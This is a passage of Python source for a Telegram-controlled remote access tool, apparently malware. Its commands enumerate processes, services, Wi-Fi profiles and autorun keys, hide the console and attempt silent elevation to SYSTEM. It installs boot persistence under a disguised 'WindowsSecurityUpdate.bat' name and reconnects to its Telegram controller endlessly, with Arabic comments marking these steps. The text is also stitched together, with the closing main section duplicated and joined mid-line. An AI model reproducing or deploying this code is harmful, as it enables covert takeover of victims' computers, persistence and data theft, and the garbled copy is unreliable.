                  / 'WindowsSecurityUpdate.bat'
        startup.unlink(missing_ok=True)
    except Exception: pass
    send(m.chat.id, 'removed')

# ─── windows-specific ──────────────────────────────────────
@bot.message_handler(commands=['tasklist'])
def cmd_tasklist(m):
    if not auth(m): return
    if not IS_WINDOWS: return send(m.chat.id, 'use /procs')
    send(m.chat.id, '<pre>' + run('tasklist /v /fo csv', timeout=20) + '</pre>')

@bot.message_handler(commands=['services'])
def cmd_services(m):
    if not auth(m): return
    out = run('sc query state= all' if IS_WINDOWS
              else 'systemctl list-units --type=service --no-pager', timeout=20)
    send(m.chat.id, '<pre>' + out + '</pre>')

@bot.message_handler(commands=['wifi'])
def cmd_wifi(m):
    if not auth(m): return
    if not IS_WINDOWS: return send(m.chat.id, 'windows-only')
    send(m.chat.id, '<pre>' + run('netsh wlan show profiles', timeout=15) + '</pre>')

@bot.message_handler(commands=['startup'])
def cmd_startup(m):
    if not auth(m): return
    if not IS_WINDOWS: return send(m.chat.id, 'windows-only')
    cmd = ('reg query HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run & '
           'reg query HKLM\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run')
    out = run(cmd, timeout=15)
    send(m.chat.id, '<pre>' + out + '</pre>')

@bot.message_handler(commands=['hide'])
def cmd_hide(m):
    if not auth(m): return
    if not IS_WINDOWS: return send(m.chat.id, 'windows-only')
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd: ctypes.windll.user32.ShowWindow(hwnd, 0)
        send(m.chat.id, 'hidden')
    except Exception as e: send(m.chat.id, f'[error] {e}')

@bot.message_handler(commands=['elevate'])
def cmd_elevate(m):
    if not auth(m): return
    if not IS_WINDOWS: return send(m.chat.id, 'windows-only')
    if is_admin() or _is_system(): return send(m.chat.id, 'already elevated')
    send(m.chat.id, 'attempting silent elevation...')
    self_elevate_via_task()
    send(m.chat.id, 'if it worked, bot reconnects as SYSTEM in ~3s')

@bot.message_handler(commands=['exit'])
def cmd_exit(m):
    if not auth(m): return
    send(m.chat.id, 'shutting down.')
    os._exit(0)

@bot.message_handler(func=lambda m: True)
def fallback(m):
    if auth(m): send(m.chat.id, 'unknown. /help')

# ─── main ──────────────────────────────────────────────────
def _shutdown(sig, frm):
    os._exit(0)

def main():
    try: install_boot_persistence()
    except Exception: pass

    if IS_WINDOWS and not (is_admin() or _is_system()):
        try: self_elevate_via_task()
        except Exception: pass

    while True:
        try:
            bot.infinity_polling(timeout=20, long_polling_timeout=15)
        except Exception:
            time.sleep(10)

if __name__ == '__main__':
    if not NOCONSOLE:
        signal.signal(signal.SIGINT, _shutdown)
        if not IS_WINDOWS:
            signal.signal(signal.SIGTERM, _shutdown)
    try:
        main()
    except Exception:
        os._exit(0)  send(m.chat.id, 'shutting down.')
    os._exit(0)

@bot.message_handler(func=lambda m: True)
def fallback(m):
    if auth(m): send(m.chat.id, 'unknown. /help')

# ─── main ───────────────────────────────────────────────────
def _shutdown(sig, frm):
    os._exit(0)

def main():
    # 1) تثبيت البقاء أولاً — قبل أي شيء آخر
    try: install_boot_persistence()
    except Exception: pass

    # 2) محاولة رفع الصلاحيات بصمت (مرة واحدة)
    if IS_WINDOWS and not (is_admin() or _is_system()):
        try: self_elevate_via_task()
        except Exception: pass

    # 3) الحلقة الرئيسية — إعادة اتصال تلقائي بلا نهاية
    while True:
        try:
            bot.infinity_polling(timeout=20, long_polling_timeout=15)
        except Exception:
            time.sleep(10)

if __name__ == '__main__':
    if not NOCONSOLE:
        signal.signal(signal.SIGINT, _shutdown)
        if not IS_WINDOWS:
            signal.signal(signal.SIGTERM, _shutdown)
    try:
        main()
    except Exception:
        os._exit(0)